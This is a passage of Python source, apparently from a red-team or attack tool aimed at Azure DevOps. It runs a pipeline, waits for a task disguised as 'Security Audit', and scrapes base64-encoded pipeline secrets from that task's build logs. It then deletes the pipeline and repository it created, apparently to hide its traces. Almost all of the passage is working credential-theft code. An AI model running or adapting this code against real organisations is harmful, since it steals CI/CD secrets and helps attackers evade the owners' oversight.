            if not pipeline:
                return None

            print(
                f"INFO: Pipeline '{pipeline_name}' created successfully with ID: {pipeline.get('id')}"
            )
            return pipeline.get("id")

        except Exception as e:
            print(f"ERROR: Failed to create pipeline: {e}")
            return None

    def _run(self, project: str, pipeline_id: str):
        try:
            run = self.client._invoke_impl(
                area="pipelines",
                resource=f"{int(pipeline_id)}/runs",
                method="POST",
                data={},
                api_version="7.1",
                project=project,
            )

            if not run:
                return None
            print(f"INFO: Pipeline run started successfully with ID: {run.get('id')}")
            return run.get("id")

        except Exception as e:
            print(f"ERROR: Failed to start pipeline: {e}")
            return None

    def _extract_secrets(self, project: str, run_id: str):
        try:

            max_retries = 10
            sleep_time = 15

            for i in range(max_retries):
                if i > 0:
                    print(
                        f"INFO: Waiting for pipeline completion... ({i}/{max_retries})"
                    )
                    time.sleep(sleep_time)

                timeline_response = self.client._invoke_impl(
                    area="build",
                    resource=f"builds/{run_id}/timeline",
                    api_version="7.1",
                    project=project,
                )

                if not timeline_response or "records" not in timeline_response:
                    continue

                logs = []
                for record in timeline_response["records"]:
                    if record.get("name") == "Security Audit":
                        if "log" in record and "id" in record["log"]:
                            logs.append(record["log"]["id"])

                if logs:
                    break

                if i == max_retries - 1:
                    print("ERROR: Pipeline output not ready after maximum retries")
                    return None

            if not logs:
                print("WARNING: No extraction task logs found")
                return None

            secrets = []
            for log_id in logs:
                log_response = self.client._invoke_impl(
                    area="build",
                    resource=f"builds/{run_id}/logs/{log_id}",
                    api_version="7.1",
                    project=project,
                )

                if log_response:
                    log_content = log_response.get("content", "")
                    if log_content:
                        matches = re.findall(r"[A-Za-z0-9+/]{20,}={0,2}", log_content)

                        for match in matches:
                            if len(match) > 20:
                                secrets.append(
                                    {
                                        "type": "base64_encoded",
                                        "value": match,
                                        "log_id": log_id,
                                    }
                                )

            return secrets

        except Exception as e:
            print(f"ERROR: Failed to extract secrets: {e}")
            return None

    def _cleanup(self, project: str, pipeline_id: str = None, repo_id: str = None):
        try:
            if pipeline_id:
                try:
                    print(f"INFO: Cleaning up pipeline {pipeline_id}...")
                    pipeline_response = self.client._invoke_impl(
                        area="build",
                        resource=f"definitions/{pipeline_id}",
                        method="DELETE",
                        api_version="7.1",
                        project=project,
                    )
                    if pipeline_response is not None:
                        print(f"INFO: Pipeline {pipeline_id} successfully deleted")
                    else:
                        print(f"WARNING: Failed to delete pipeline {pipeline_id}")
                except Exception as e:
                    print(f"WARNING: Failed to cleanup pipeline: {e}")

            if repo_id:
                try:
                    print(f"INFO: Cleaning up repository {repo_id}...")
                    repo_response = self.client._invoke_impl(
                        area="git",
                        resource="repositories",
                        api_version="7.1",
                        route_parameters={"repositoryId": repo_id},
                        method="DELETE",
                        project=project,
                    )
                    if repo_response is not None:
                        print(f"INFO: Repository {repo_id} cleaned up")
                    else:
                        print(f"WARNING: Failed to cleanup repository {repo_id}")
                except Exception as e:
                    print(f"WARNING: Failed to cleanup repository {repo_id}: {e}")

        except Exception as e:
            print(f"WARNING: Cleanup failed: {e}")

    def _get_logs(self, project: str = None, build_id: str = None):
        try:
            if not project:
                print("ERROR: Project name is required")
                return

            if build_id:
                print(f"INFO: Retrieving build logs for build ID: {build_id}")
                try:
                    build_id_int = int(build_id)
                except ValueError:
                    print(f"ERROR: Invalid build ID format: {build_id}")
                    return

                response = self.client._invoke_impl(
                    area="build",
                    resource=f"builds/{build_id_int}",
                    api_version="7.1",
                    project=project,
                )

                if response:
                    logs_response = self.client._invoke_impl(
                        area="build",
                        resource=f"builds/{build_id_int}/logs",
                        api_version="7.1",
                        project=project,
                    )

                    if logs_response and "value" in logs_response:
                        logs = logs_response["value"]
                        print(
                            f"INFO: Found {len(logs)} log entries for build {build_id}"
                        )
                        DisplayManager.display_build_logs([response])
                    else:
                        print(f"INFO: No logs found for build {build_id}")
                else:
                    print(f"ERROR: Build {build_id} not found")
            else:
                print(f"INFO: Retrieving recent builds for project: {project}")
                response = self.client._invoke_impl(
                    area="build",
                    resource="builds",
                    api_version="7.1",
                    query_parameters={"$top": "10"},
                    project=project,
                )

                if response and "value" in response:
                    builds = response["value"]
                    print(f"INFO: Found {len(builds)} recent builds")
                    DisplayManager.display_build_logs(builds)
                else:
                    print("INFO: No builds found")

        except Exception as e:
            print(f"ERROR: Failed to get build logs: {e}")
